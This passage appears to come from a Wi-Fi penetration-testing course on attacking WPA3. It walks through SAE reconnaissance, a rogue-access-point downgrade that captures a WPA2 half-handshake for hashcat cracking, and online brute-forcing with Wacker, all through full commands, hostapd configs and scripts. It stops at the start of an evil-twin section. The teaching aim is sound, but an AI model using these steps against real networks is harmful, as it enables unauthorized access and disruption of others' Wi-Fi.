As we have seen with OWE, reconnaissance provides us with valuable insight regarding an AP's wireless capabilities and its current configuration. With SAE, the importance of proper recon is just as crucial. SAE introduces different handshake and client‑behavior artifacts. With that said, the overall goal of our reconnaissance remains the same: identify the precise WPA3 mode in use, collect relevant metadata, then conduct offline analysis using tools like `Airodump-ng` and `Wireshark`.

---

### Performing the Recon

Consider the following Airodump-ng output.

```shell
sudo airodump-ng wlan0mon

CH  9 ][ Elapsed: 6 s ][ xxxx-xx-xx xx:xx 

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 F8:14:20:98:f5:F1  -52        3        0    0   4  324   WPA3 CCMP   SAE  HTB-Secure        
 cd:7d:03:da:2a:98  -47        6        0    0   5  456   WPA2 CCMP   PSK  SomeOtherNetwork
 da:0d:35:35:5d:e8  -45        1        0    0   5  321   WPA2 CCMP   PSK  SomeOtherNetwork
 1b:79:3d:5f:67:ac  -47        3        0    0   6  656   WPA2 CCMP   PSK  SomeOtherNetwork
 42:68:a7:9e:6c:46  -48        5        0    0   3  454   WPA2 CCMP   PSK  SomeOtherNetwork
 0a:91:58:c7:78:1a  -44        0        0    0   5  414   WPA2 CCMP   PSK  SomeOtherNetwork
 3f:fc:8a:16:57:98  -51        4        0    0   5  343   WPA2 CCMP   PSK  SomeOtherNetwork
 ca:58:69:bc:ca:45  -27        8        0    0   8  676   WPA2 CCMP   PSK  SomeOtherNetwork
 47:35:2d:e2:27:09  -36        4        0    0   9  866   WPA2 CCMP   MGT  SomeOtherNetwork
```

Let's assume we are performing recon on the SAE network with BSSID `F8:14:20:98:f5:F1`. Once we've identifed the target AP, we run a focused `airodump-ng` scan that specifies the channel, the BSSID, and outputs the results to a file. 

```shell
sudo airodump-ng -c 4 --bssid F8:14:20:98:f5:F1 wlan0mon -w wpa3

 CH  4 ][ Elapsed: 6 s ][ xxxx-xx-xx xx:xx ][ WPA handshake: F8:14:20:98:f5:F1 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 F8:14:20:98:f5:F1    0 100       54        0    0   4  324   WPA3 CCMP   SAE  HTB-Secure    

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 F8:14:20:98:f5:F1  82:CB:0c:64:a9:B4  -30    0 - 1      0        1  PMKID
```


If a new client connects or a previous client reconnects to the access point, we would observe a handshake capture in Airodump-ng. However, since this is a WPA3 handshake, it cannot be cracked in the same way as WPA2 (i.e., through offline dictionary or brute-force attacks against the PSK).

We can confirm the presence of a complete handshake by running Cowpatty in check mode. The `-c` flag enables handshake validation, and `-r` specifies the capture file to analyze.

```shell
cowpatty -c -r wpa3-01.cap

cowpatty 4.8 - WPA-PSK dictionary attack. <jwright@hasborg.com>

End of pcap capture file, incomplete four-way handshake exchange.  Try using a
different capture.
```

Cowpatty will report that the handshake is not a valid WPA/WPA2 handshake, confirming that we are dealing with WPA3 traffic.

To gather more detailed information about our target access point's capabilities, we can analyze the capture file in Wireshark. Specifically, we want to look at `Beacon frames`, since these management frames advertise the supported security standards and cipher suites of the AP.

We can filter for Beacon frames using the following Wireshark display filter:

`(wlan.fc.type == 0) && (wlan.fc.type_subtype == 0x08)`

![Wireshark entry: Beacon frame from Unionman_4d:e6:f1 to Broadcast. Protocol: 802.11, Length: 404. SSID: HTB-Secure.](images/module-304-031.png)

Once we locate a Beacon frame, we expand the IEEE 802.11 Wireless Management section. Depending on the AP's configuration and which IEEE standards it supports, several sub-tabs may appear. The most relevant one is the `RSN Information (Robust Security Network)` tab.

![Wireshark details for IEEE 802.11 Wireless Management: SSID HTB-Secure, Current Channel 4. RSN Information: Group Cipher Suite AES, AKM SAE (SHA256), Group Management Cipher Suite BIP (128).](images/module-304-030.png)

For example, let's say we observe the following:

1. `Authentication Key Management (AKM) List` -  Shows SAE (Simultaneous Authentication of Equals)
2. `Group Management Cipher Suite` - Indicates BIP (Broadcast/Multicast Integrity Protocol)

Based on these, we can conclude that the AP is operating in `WPA3-SAE (Personal, Solo)` mode.

Now, suppose we encounter another WPA3 access point that lists support for both PSK and SAE authentication. In such cases, it may be possible to conduct a `Downgrade Attack` against connected clients, forcing them to use WPA2-PSK instead of WPA3-SAE. However, this depends on whether the [Transition Disable](https://cyber-fi.net/index.php/2024/03/20/wpa3-transition-disable/) mechanism has been implemented, which explicitly prevents clients from falling back to less secure modes.

![RSN Information: Group Cipher Suite AES (CCM), Pairwise Cipher Suite Count 1, AKM Suite Count 2, AKM List includes PSK and SAE (SHA256).](images/module-304-029.png)

The presence of both authentication methods in the AKM (Authentication Key Management) list typically means that the AP is operating in transition mode. However, the output from Airodump-ng may appear identical to that of a WPA3-SAE (solo) AP. For this reason, it's essential to always inspect the RSN Information field within beacon frames to distinguish between the two.

---

Within the RSN Information section, the `RSN Capabilities` field provides additional insights into the AP's security posture, such as:

1. `Pre-Authentication Support` – Determines whether the AP supports Fast BSS Transition (802.11r), which is often implemented in WPA3-Enterprise or roaming-enabled WPA3-Personal networks.
2. `Management Frame Protection (MFP)` – Indicates whether Protected Management Frames (PMF) are supported, enabled, or required. PMF is a core security feature in WPA3, as it protects against deauthentication and disassociation attacks.

Knowing this, we can assume that Management Frame Protection (MFP) will always be required on WPA3-SAE (solo) mode access points. 

![RSN Information: Group Cipher Suite AES (CCM), Pairwise Cipher Suite Count 1, AKM Suite SAE (SHA256), Pre-Auth not supported, Management Frame Protection Required and Capable.](images/module-304-028.png)

However, for WPA2/WPA3 transition mode APs, MFP may not always be enforced, since these networks still support a WPA2 variant of authentication that does not strictly require it.

![RSN Capabilities: Pre-Auth not supported, Management Frame Protection Required: False, Capable: True.](images/module-304-027.png)

In addition to MFP details, many modern routers also advertise support for Target Wake Time (TWT) within their capabilities. This field specifies whether TWT is protected (1) or not (0). TWT is a feature designed to reduce channel contention and conserve client power by allowing clients and access points to negotiate specific wake/sleep schedules. In practice, this coordination helps minimize unnecessary spectral congestion (channel contention), improve airtime fairness, and save power for clients.

![RSN eXtension: Protected TWT Operations Support: 0, SAE Hash to element: 1.](images/module-304-026.png)

It is also worth verifying during recon whether the target access point is operating on Wi-Fi 6 (IEEE 802.11ax) or Wi-Fi 5 (IEEE 802.11ac). Identifying the wireless standard can help determine whether additional frequency bands need to be monitored, since newer APs often leverage multiple bands.


![HE Capabilities and Operation: IEEE Std 802.11ax/D3.0, Tag Number: Element ID Extension (255).](images/module-304-025.png)

Many WPA3-capable access points will utilize `802.11ax` to enable dual-band or tri-band operation. This not only promotes efficiency and spectrum utilization but also ensures a higher quality of service for connected clients.

---

## Choosing the Appropriate Attack Vector

#### Scenario A: Transition Mode Present

If the target AP exhibits the following characteristics:

1. WPA2/WPA3 support (both PSK and SAE listed in AKM)
2. IEEE 802.11ax (Wi-Fi 6) support
3. IEEE 802.11w (PMF) supported in some capacity

Then a downgrade attack may be viable, as clients could potentially be coerced into `WPA2-PSK` despite WPA3 being available.

#### Scenario B: WPA3-SAE (Solo) Enforced

If the target AP exhibits the following characteristics:

1. WPA3-SAE only (AKM lists SAE exclusively)
2. IEEE 802.11ax (Wi-Fi 6) support
3. IEEE 802.11w (PMF) required

In this case, feasible options shift toward online password-guessing attempts (e.g., with tools designed for SAE) or social-engineering based approaches such as an evil-twin with captive portal, potentially combined with a second rogue AP to induce MAC collisions and create service disruption.


---

## Next Steps

In the next section, we will focus on employing a rogue AP to force a downgrade on targets that advertise both PSK and SAE through transition mode, enabling capture of WPA2 handshake suitable for offline brute-force.


# SAE Downgrade Attack

---

When targeting a WPA3-SAE access point, a downgrade attack can considered if the access point is operating in transition mode (WPA2/WPA3-Mixed), as determined during reconnaissance, it may be possible to force clients to connect using a WPA2-PSK connection.

For instance, by setting up a rogue access point configured with `WPA2-PSK`, we can coerce clients to connect even if the PSK for the WPA3 network is unknown. This allows us to capture a `half-handshake`, which can then be leveraged to retrieve the PSK for the target network. In this section, we will examine the mechanics of the half-handshake vulnerability and demonstrate how it can be exploited to recover the PSK on a WPA3 network operating in WPA2/WPA3 transition mode.

---

## The Half-Handshake Vulnerability

When targeting WPA/WPA2 networks, it is possible to recover the pre-shared key (PSK) using offline dictionary or brute-force attacks, even if the captured handshake is incomplete. Specifically, in the context of the half-handshake vulnerability, sufficient information can be obtained from just `Message 1` and `Message 2` of the four-way handshake to successfully crack the PSK.

![Diagram of a two-step handshake between Client and Access Point. M1: Anonce, HMAC-SHA1(MIC) or AES-CMAC(MIC) from Client to Access Point. M2: Snonce, MIC from Access Point to Client.](images/module-304-032.png)

First, the Pairwise Master Key (PMK) in WPA/WPA2 is derived using the following equation:

`PMK=PBKDF2(HMAC-SHA1, PSK, SSID, 4096, 256)`

By default, the PSK is unknown to us, and the PMK is neither shared directly nor transmitted by the client or access point. The half-handshake vulnerability, however, exploits the information exchanged between the AP and client during the first two messages of the four-way handshake.

During Message 1, we can intercept the following information from the AP’s transmission:

- Anonce
- MIC (Generated with HMAC-SHA1)
- MIC (Generated with AES-CMAC in the case of 802.11w)

Then during message two from the client, we intercept the following information:

- Snonce
- MIC
- WPA Key Data

At this stage, the client and access point have exchanged sufficient information to compute the Pairwise Transient Key (PTK). The PTK is derived using the following equation:

`PTK=PRF-512(PMK, Anonce, Snonce, AP_MAC, Client_MAC)`

By intercepting the first and second messages of the handshake, we obtain the following information:

- Anonce
- Snonce
- AP_MAC
- Client_MAC
- SSID

The Key Confirmation Key (KCK) is derived from the PTK and is used to generate the Message Integrity Code (MIC) observed in the second message: 

`KCK=PTK[0:16]`

Here, the KCK corresponds to the first 128 bits of the PTK. Upon receiving the MIC from the second message, we can estimate the KCK using the following algorithm:

`MIC=HMAC-SHA1(KCK, payload_data)`

The payload_data is extracted from our captured handshake. By comparing the computed MIC with the captured MIC, we can effectively reverse-engineer the KCK, revealing the first 128 bits of the PTK.


When cracking a WPA/WPA2 handshake, whether using `Aircrack-ng`, `Hashcat`, `John the Ripper`, `Cowpatty` or a similar tool, the software computes each possible PTK iteration using the intercepted Anonce, Snonce, AP_MAC, Client_MAC, and SSID, along with each password guess from the wordlist or mask. The cracking process works as follows:

1. `PMK Calculation`: For each password guess, the tool calculates the Pairwise Master Key (PMK) using: PMK=PBKDF2(HMAC-SHA1, PSK, SSID, 4096, 256)
2. `PTK Calculation`: Next, the tool computes the Pairwise Transient Key (PTK) using: PTK=PRF-512(PMK, Anonce, Snonce, AP_MAC, Client_MAC)
3. `KCK Comparison`: The first 128 bits of the PTK correspond to the Key Confirmation Key (KCK): KCK=PTK[0:16]

The tool then compares this computed KCK to the KCK extracted from the MIC in the captured handshake:
- If KCKa = KCKb, the password guess is likely correct.
- If KCKa != KCKb, the cracking process continues with the next password guess.

When cracking a full WPA handshake, having `Messages 3` and `4` helps reduce false positives caused by the birthday effect, where two different passwords may generate similar hash values. For example: 

`HMAC-SHA1(HelloWorld) could be similar to HMAC-SHA1(helloworld)`

In the case of the half-handshake vulnerability, even if two passwords produce similar hashes, we can still narrow down the correct PSK. An online brute-force verification may then be used to confirm the exact password quickly. For instance, if the first guess is not correct, we might attempt variations such as:

- `HelloWorld`
- `Helloworld`
- `helloWorld`
- `helloworld`

This verification process is significantly faster than performing the initial password computation and PTK derivation from scratch.

---

### Enumeration

To begin, we must first collect information about the target access point. This can be accomplished by enabling monitor mode on our wireless interface using `airmon-ng`, and then scanning for available Wi-Fi networks with `airodump-ng`.

```shell
airodump-ng wlan0mon -w WPA

 CH  1 ][ Elapsed: 24 s ][ 2025-08-23 23:47 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH 
                                         
 D8:D6:3D:EB:29:D5  -28   0       19        0    0   1   54   WPA3 CCMP   SAE  HTB-Secure

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Pro

 D8:D6:3D:EB:29:D5  8A:63:5C:69:C9:71  -29    0 -11      0        6
```

From the output above, we can determine the following details:

- `BSSID`: D8:D6:3D:EB:29:D5
- `SSID`: HTB-Secure
- `Operating Channel`: 1

With this information, we now have sufficient data to configure our `rogue access point`. Additionally, it is important to verify whether a downgrade attack is feasible. This can be done by inspecting the capture file in `Wireshark` and examining the `RSN Information` tab within a beacon frame to check the supported authentication and encryption methods.

![Network packet list showing 802.11 protocol traffic. Destination includes multiple "Broadcast" entries. First entry is a Beacon frame with SSID "HTB-Secure."](images/module-304-035.png)
![Beacon frame details for SSID "HTB-Secure." RSN Information: Group Cipher Suite AES (CCM), AKM Suite Count 2, includes PSK and SAE (SHA256).](images/module-304-034.png)


Within the `RSN Information` of a `Broadcast frame`, the `Authentication and Key Management (AKM) list` indicates the supported authentication methods. If both `PSK` and `SAE` are present, the access point supports `WPA2-PSK` as well as `WPA3-SAE`. This configuration allows us to perform a downgrade attack, forcing clients to connect via `WPA2-PSK` and enabling the capture of a half-handshake, which can subsequently be subjected to brute-force attacks.

![RSN Capabilities: Pre-Auth not supported, Management Frame Protection Required: False, Capable: True.](images/module-304-033.png)

We should also verify whether Management Frame Protection (MFP/PMF) is required. In the output above, it is set to `false`, meaning the network is susceptible to `deauthentication attacks`, which can be used to forcibly disconnect clients from the access point.

---

### Performing the Attack

Once the necessary information about the target access point has been collected, we can proceed to set up our rogue access point for the downgrade attack. The first step is to create and configure the hostapd configuration file (`hostapd.conf`). 

```config
# Interface and SSID Configuration
ssid=HTB-Secure
hw_mode=g
channel=1
interface=wlan1

#WPA2 AP Configuration
wpa=2
wpa_key_mgmt=WPA-PSK

#CCMP for RSN Pairwise Suite and Open System Authentication
rsn_pairwise=CCMP
auth_algs=1

#Fake Key to get half-handshake
wpa_passphrase=FAKEPASSWORD
```

Key parameters in the above configuration file include:

- `SSID`: Set to match the target AP
- `Channel`: Set to match the target AP
- `Authentication`: WPA2 (wpa_key_mgmt=WPA-PSK)
- `WPA Passphrase`: A placeholder such as FAKEPASSWORD (used to capture the half-handshake)

This configuration enables the rogue AP to mimic the target, facilitating the capture of handshake data for subsequent brute-force analysis.

Next, we modify the MAC address of the wireless interface that will host the rogue access point (`wlan1`) to match the BSSID of the target access point. 

```shell
sudo ifconfig wlan1 down
sudo macchanger -m D8:D6:3D:EB:29:D5 wlan1
sudo ifconfig wlan1 up
```

Next, we begin capturing handshake data using airodump-ng, saving it to a file to record the half-handshake:

```shell
sudo airodump-ng -c 1 --bssid D8:D6:3D:EB:29:D5 wlan0mon -w halfhandshake
```

Alternatively, if only a single interface is available (e.g., `wlan1`) and it is also hosting the rogue access point, we can capture its traffic directly using `tcpdump`:

```shell
sudo tcpdump -i wlan1 -w half-handshake.cap
```

Finally, we launch our rogue access point using `hostapd` with the previously configured configuration file. This command starts the rogue AP, allowing clients to connect and enabling the capture of the half-handshake for subsequent analysis and brute-force attacks.

```shell
hostapd hostapd.conf 

rfkill: Cannot open RFKILL control device
wlan1: interface state UNINITIALIZED->ENABLED
wlan1: AP-ENABLED 
wlan1: STA 42:37:e5:49:e8:85 IEEE 802.11: authenticated
wlan1: STA 42:37:e5:49:e8:85 IEEE 802.11: authenticated
wlan1: STA 42:37:e5:49:e8:85 IEEE 802.11: associated (aid 1)
wlan1: AP-STA-POSSIBLE-PSK-MISMATCH 42:37:e5:49:e8:85
wlan1: AP-STA-POSSIBLE-PSK-MISMATCH 42:37:e5:49:e8:85
wlan1: AP-STA-POSSIBLE-PSK-MISMATCH 42:37:e5:49:e8:85
wlan1: AP-STA-POSSIBLE-PSK-MISMATCH 42:37:e5:49:e8:85
```

Once a client connects to the rogue access point, the hostapd output will display: `AP-STA-POSSIBLE-PSK-MISMATCH`. This indicates that the client successfully connected, but the PSK did not match because a placeholder password (e.g., `FAKEPASSWORD`) was used. Despite this mismatch, the half-handshake, comprising `Message 1` and `Message 2` would be captured and can be utilized for offline brute-force attacks to recover the correct PSK.

<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b>Note:</b> Since MFP/PMF is disabled, we can also perform a deauthentication attack using aireplay-ng against connected clients. This can be particularly useful if clients do not automatically connect to our rogue AP, as forcing a disconnection may encourage them to re-associate with our setup.
</div>
<br>


Next, we can use `CowPatty` to verify whether the captured handshake is valid. To perform this check, use the following command, specifying check mode with `-c` and providing the capture file with `-r`:

```shell
cowpatty -c -r halfhandshake-01.cap 

cowpatty 4.8 - WPA-PSK dictionary attack. <jwright@hasborg.com>

Collected all necessary data to mount crack against WPA2/PSK passphrase.
```

A successful output from CowPatty indicates that the handshake has been captured correctly. We can then use `hcxpcapngtool` to convert the capture file into a hash format compatible with `Hashcat` for offline cracking:


```shell
hcxpcapngtool -o hash halfhandshake-01.cap

hcxpcapngtool 6.2.5 reading from halfhandshake-01.cap...

summary capture file
--------------------
file name................................: halfhandshake-01.cap
version (pcap/cap).......................: 2.4 (very basic format without any additional information)
timestamp minimum (GMT)..................: 25.08.2025 01:33:05
timestamp maximum (GMT)..................: 25.08.2025 01:36:34
used capture interfaces..................: 1
link layer header type...................: DLT_IEEE802_11 (105) very basic format without any additional information about the quality
endianness (capture system)...............: little endian
packets inside...........................: 628
ESSID (total unique).....................: 1
BEACON (total)...........................: 1
BEACON (detected on 2.4 GHz channel).....: 1 
<SNIP>

session summary
---------------
processed cap files...................: 1
```

We can inspect the hash to verify that it's the format we expect.

```shell
cat hash

WPA*02*a07803122b79c3f6fd994526ed4799fd*d8d63deb29d5*8a635c69c971*4854322d536563757265*1c196171bca742e4a31268b0fe90774e3bcf94ee654e07ad9b14ca6044c3a6e9*0103007502010a0000000000000000000204f8462423c1a5471b003440aa8d431529ed56099cb35591b67a919c7f3ad1b2000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001630140100000fac040100000fac040100000fac020000*00
```

To crack the hash, we use the `-m 22000` option in Hashcat, followed by the hash file and the wordlist we want to use for the brute-force attack.

```shell
hashcat -m 22000 --force hash /opt/wordlist.txt

hashcat (v6.2.5) starting

You have enabled --force to bypass dangerous warnings and errors!
This can hide serious problems and should only be done when debugging.
Do not report hashcat issues encountered when using --force.

OpenCL API (OpenCL 2.0 pocl 1.8  Linux, None+Asserts, RELOC, LLVM 11.1.0, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
=====================================================================================================================================
* Device #1: pthread-AMD EPYC 7302P 16-Core Processor, 1433/2930 MB (512 MB allocatable), 2MCU

Minimum password length supported by kernel: 8
Maximum password length supported by kernel: 63

INFO: All hashes found in potfile! Use --show to display them.

Started: Thu Aug 29 21:35:09 2024
Stopped: Thu Aug 29 21:35:09 2024
```


# Online Brute-Forcing

---

When WPA3-SAE operates in solo mode, cracking the Dragonfly handshake using offline dictionary or brute-force attacks becomes highly impractical. Consequently, we may need to rely on online brute-force techniques to obtain the correct password. 

![Diagram showing an attacker attempting to connect to a WPA3-SAE access point. First message: "Hey is this the correct Password?" Second message: "NO here’s a Deauthentication."](images/module-304-036.png)

In an online brute-force attack, the attacker repeatedly attempts to connect to the access point (AP) with different password guesses until a successful connection is established. The [Wacker](https://github.com/blunderbuss-wctf/wacker) tool facilitates this process, with a few added features to make our job easier. In this section, we will cover preliminary reconnaissance steps and demonstrate how to use this tool to attempt the password recovery on a WPA3-SAE access point.

---

### Enumeration

To begin, we must first collect information about the target access point. This can be accomplished by enabling monitor mode on our wireless interface using `airmon-ng`, then scanning for available Wi-Fi networks with `airodump-ng`. 


```shell
airodump-ng wlan0mon -w WPA

 CH  1 ][ Elapsed: 24 s ][ 2025-08-23 23:47 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH 
                                         
 D8:D6:3D:EA:27:D3  -28   0       19        0    0   1   54   WPA3 CCMP   SAE  HackMe  

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Pro
```

The captured data can subsequently be analyzed in `Wireshark` to extract relevant details about the access point.

![Beacon frame details for SSID "HackMe." RSN Information: Group Cipher Suite AES (CCM), AKM Suite SAE (SHA256).](images/module-304-037.png)


From the Wireshark output above, we can see that the `Auth Key Management (AKM) List` only includes SAE. This indicates that a downgrade attack is not possible. If both `PSK` and `SAE` were present, a downgrade attack could be attempted. Since only SAE is supported, we can proceed with the online brute-force attack against the access point.

### Performing the Bruteforce

The Wacker tool has already been downloaded and configured inside the `/opt` directory. 

```shell
git clone https://github.com/blunderbuss-wctf/wacker.git

Cloning into 'wacker'...
remote: Enumerating objects: 1565, done.
remote: Counting objects: 100% (218/218), done.
remote: Compressing objects: 100% (169/169), done.
remote: Total 1565 (delta 78), reused 49 (delta 49), pack-reused 1347 (from 1)
Receiving objects: 100% (1565/1565), 5.05 MiB | 11.91 MiB/s, done.
Resolving deltas: 100% (559/559), done.
```

Once the repository has been cloned, navigate to the project directory and follow the installation steps to install the tool

```shell
cd /opt/wacker
cp defconfig wpa_supplicant-2.10/wpa_supplicant/.config
git apply wpa_supplicant.patch
cd wpa_supplicant-2.10/wpa_supplicant && make -j4
```

To begin the attack, navigate to the tool's location by running:

```shell
cd /opt/wacker
```

#### Using Wacker
```shell
wacker.py [-h] --wordlist WORDLIST --interface INTERFACE --bssid BSSID --ssid SSID --freq FREQ [--start START_WORD] [--debug]
```

- `-h`: Shows the help message and exit
- `--wordlist`: Wordlist to use for bruteforce
- `--interface`: Interface to use for attack
- `--bssid`: The BSSID of the target AP
- `--ssid`: The SSID of the target AP
- `--freq`: Frequence of the target AP
- `--start`: Word to start with in the wordlist
- `--debug`: Show verbose logging output

The Wacker tool requires us to specify the frequency that our target AP is operating on. For the 2.4G band, we know that there are 14 channels of operation. Each of these channels have the respective frequencies.
  
#### 2.4G Wi-Fi Channel Frequencies
| Channel | Frequency |
| ----------- | ----------- |
| `1` | 2412 MHz |
| `2` | 2417 MHz |
| `3` | 2422 MHz |
| `4` | 2427 MHz |
| `5` | 2432 MHz |
| `6` | 2437 MHz |
| `7` | 2442 MHz |
| `8` | 2447 MHz |
| `9` | 2452 MHz |
| `10` | 2457 MHz |
| `11` | 2462 MHz |
| `12` | 2467 MHz |
| `13` | 2472 MHz |
| `14` | 2484 MHz |

Since our example target AP is channel 1, the frequency is `2412` MHz. Therefore, We can initiate the brute-force attack by executing the following command:

```shell
sudo python3 wacker.py --interface wlan1 --wordlist /opt/wordlist.txt --ssid HackMe --freq 2412  --bssid D8:D6:3D:EB:29:D5

Starting wpa_supplicant...
Successfully initialized wpa_supplicant
rfkill: Cannot open RFKILL control device
Start time: 23 Aug 2025 23:49:14
     221 / 14344393 words (0.00%) :  143 words/sec : 0.001 hours lapsed :    27.89 hours to exhaust (25 Aug 2025 03:42:34)
Found the password: '<SNIP>'

Stop time: 23 Aug 2025 23:49:17
```

The output above confirms a successful password retrieval. It appears we were lucky, and the correct password was only 221 lines into the wordlist. If the password was instead at line 500000, the attack would take a considerable amount of time. Luckily, Wacker has a solution.

---

### Bruteforcing With Multiple Interfaces

To accelerate the online brute-force attack, Wacker can utilize multiple interfaces to attempt password guesses simultaneously. For example, with four interfaces running in parallel, we can perform four password attempts at a time and increase the rate of attack exponentially.

![Diagram of an attacker using multiple WLAN interfaces to test passwords against a WPA3-SAE access point. Each interface sends a "Hey is passwordX correct?" message. WLAN4 receives confirmation: "password5 is correct."](images/module-304-038.png)

We can use the `iwconfig` command to check how many wireless interfaces are available on the system:

```shell
iwconfig

lo        no wireless extensions.

eth0      no wireless extensions.

wlan0     IEEE 802.11  ESSID:off/any  
          Mode:Managed  Access Point: Not-Associated   Tx-Power=20 dBm   
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Encryption key:off
          Power Management:on
          
wlan1     IEEE 802.11  ESSID:off/any  
          Mode:Managed  Access Point: Not-Associated   Tx-Power=20 dBm   
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Encryption key:off
          Power Management:on
          
wlan2     IEEE 802.11  ESSID:off/any  
          Mode:Managed  Access Point: Not-Associated   Tx-Power=20 dBm   
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Encryption key:off
          Power Management:on
          
wlan3     IEEE 802.11  ESSID:off/any  
          Mode:Managed  Access Point: Not-Associated   Tx-Power=20 dBm   
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Encryption key:off
          Power Management:on
```

From the output above, we can see that there are four available interfaces.

Wacker also provides a script for splitting a wordlist into incremental chunks, so that each interface can work on a unique portion of the list. This prevents multiple interfaces from attempting the same passwords, reducing redundant guesses and boosting efficiency further.

For example, the following command run from `/opt/wacker` directory specifies the wordlist as `/opt/wordlist.txt` and splits it into four chunks. The number of chunks can be adjusted to match the number of available wireless interfaces.

```shell
bash split.sh 4 /opt/wordlist.txt

  3586099 wordlist.txt.aaa
  3586099 wordlist.txt.aab
  3586099 wordlist.txt.aac
  3586096 wordlist.txt.aad
 14344393 total
```

Once the wordlist has been split, we can launch the attack on each interface individually. In the example below, four separate terminals execute the corresponding command for each interface and its assigned chunk of the wordlist. With all the interfaces guessing passwords in parallel, we can sit back and enjoy the synphony of bruteforce optimization.

```shell
sudo python3 wacker.py --interface wlan0 --wordlist wordlist.txt.aaa --ssid HackMe --freq 2412 --bssid D8:D6:3D:EA:27:D3
sudo python3 wacker.py --interface wlan1 --wordlist wordlist.txt.aaa --ssid HackMe --freq 2412 --bssid D8:D6:3D:EA:27:D3
sudo python3 wacker.py --interface wlan2 --wordlist wordlist.txt.aaa --ssid HackMe --freq 2412 --bssid D8:D6:3D:EA:27:D3
sudo python3 wacker.py --interface wlan3 --wordlist wordlist.txt.aaa --ssid HackMe --freq 2412 --bssid D8:D6:3D:EA:27:D3
```

However, managing multiple terminals manually can be cumbersome. We can further accelerate the process using a simple `Bash` script. To begin, create a new script with following content named `simplify.sh` with your preferred text editor:

```bash
#!/bin/sh

xterm -e bash -c "python3 wacker.py --interface wlan0 --wordlist wordlist.txt.aaa --ssid HackMe --freq 2412 --bssid D8:D6:3D:EA:27:D3; read -p 'Attempt Finished'"&
xterm -e bash -c "python3 wacker.py --interface wlan1 --wordlist wordlist.txt.aab --ssid HackMe --freq 2412 --bssid D8:D6:3D:EA:27:D3; read -p 'Attempt Finished'"&
xterm -e bash -c "python3 wacker.py --interface wlan2 --wordlist wordlist.txt.aac --ssid HackMe --freq 2412 --bssid D8:D6:3D:EA:27:D3; read -p 'Attempt Finished'"&
xterm -e bash -c "python3 wacker.py --interface wlan3 --wordlist wordlist.txt.aad --ssid HackMe --freq 2412 --bssid D8:D6:3D:EA:27:D3; read -p 'Attempt Finished'"&
```

Each command in the script opens in a new `xterm` terminal and executes simultaneously, eliminating the need to run each command manually. To launch the multi-interface bruteforce attack using this method, simply execute the Bash script we created.

```shell
sudo bash simplify.sh
```

![Four terminal windows running a wordlist attack. Each shows progress through 3,580,099 words, speed around 55-63 words/sec, and estimated hours to exhaust ranging from 2 to 7 hours.](images/module-304-039.png)


Although online brute-forcing for WPA3 can sometimes be a time sink, as a technique it is generally effective at retrieving the password. 

---

## Moving On

In the next section, we will examine a social engineering-based evil-twin attack targeting WPA3 networks. The objective will be to induce a denial-of-service (DOS) condition between a client and its access point through MAC collisions and differences in signal strength.


# SAE Collider Evil Twin Attack

---

In WPA3 networks, traditional deauthentication attacks are ineffective due to the implementation of `802.11w` ([Protected Management Frames, PMF](https://wlan1nde.wordpress.com/2014/10/21/protected-management-frames-802-11w/)). `PMF` authenticates management frames like `deauthentication packets`, making such attacks useless. To bypass this protection, attackers can create a denial-of-service (DoS) condition to disrupt connections to the legitimate access point. This can be achieved through techniques like `MAC collisions` and the `Loud MANA` attack, where a rogue access point mimics the target network's BSSID and ESSID with the auth type set to PSK (WPA2).

Although the attacker does not have the correct password for the target AP, it still disrupts legitimate connections, potentially confusing clients. The attacker would set up two rogue access points, one with `WPA2` authentication mirroring the legitimate AP to create collision events and another with `open` rogue AP to encourage manual client connections. This approach is particularly effective on clients attempting to reconnect to the network.


![Victim connects to a fake access point mimicking HTB-Corp, set up by an attacker, instead of the legitimate network, leading to internet access.](images/module-304-040.png)

---

### Enumeration

To perform the Evil Twin attack, we will need three WLAN interfaces:

- `wlan0` : Set to monitor mode to scan the target network and identify clients and access points.
- `wlan1` : Configured in master mode to host a fake access point (AP) with the same BSSID as the target, creating a collision event.
- `wlan2` : Also configured in master mode to host an open-network access point, where clients will connect after being deauthenticated from the target network.

```shell
iwconfig

wlan0     IEEE 802.11  ESSID:off/any  
          Mode:Managed  Access Point: Not-Associated   Tx-Power=20 dBm   
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Encryption key:off
          Power Management:on

wlan1     IEEE 802.11  ESSID:off/any  
          Mode:Managed  Access Point: Not-Associated   Tx-Power=20 dBm   
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Encryption key:off
          Power Management:on
          
wlan2     IEEE 802.11  ESSID:off/any  
          Mode:Managed  Access Point: Not-Associated   Tx-Power=20 dBm   
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Encryption key:off
          Power Management:on
          
wlan3     IEEE 802.11  ESSID:off/any  
          Mode:Managed  Access Point: Not-Associated   Tx-Power=20 dBm   
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Encryption key:off
          Power Management:on
```

We begin by enabling monitor mode on our `wlan0` interface. Then, we can use `airodump-ng` to scan for available Wi-Fi networks and their associated clients.

```shell
sudo airodump-ng wlan0mon
 CH  1 ][ Elapsed: 6 s ][ 2024-12-20 10:32 

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID
 9C:9A:03:39:BD:7A  -47        7        2    0   1   54   WPA3 CCMP   SAE  HTB-Corp                    

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes
 9C:9A:03:39:BD:7A  62:BD:99:A1:9E:1B  -29    0 - 1      6        2 
```

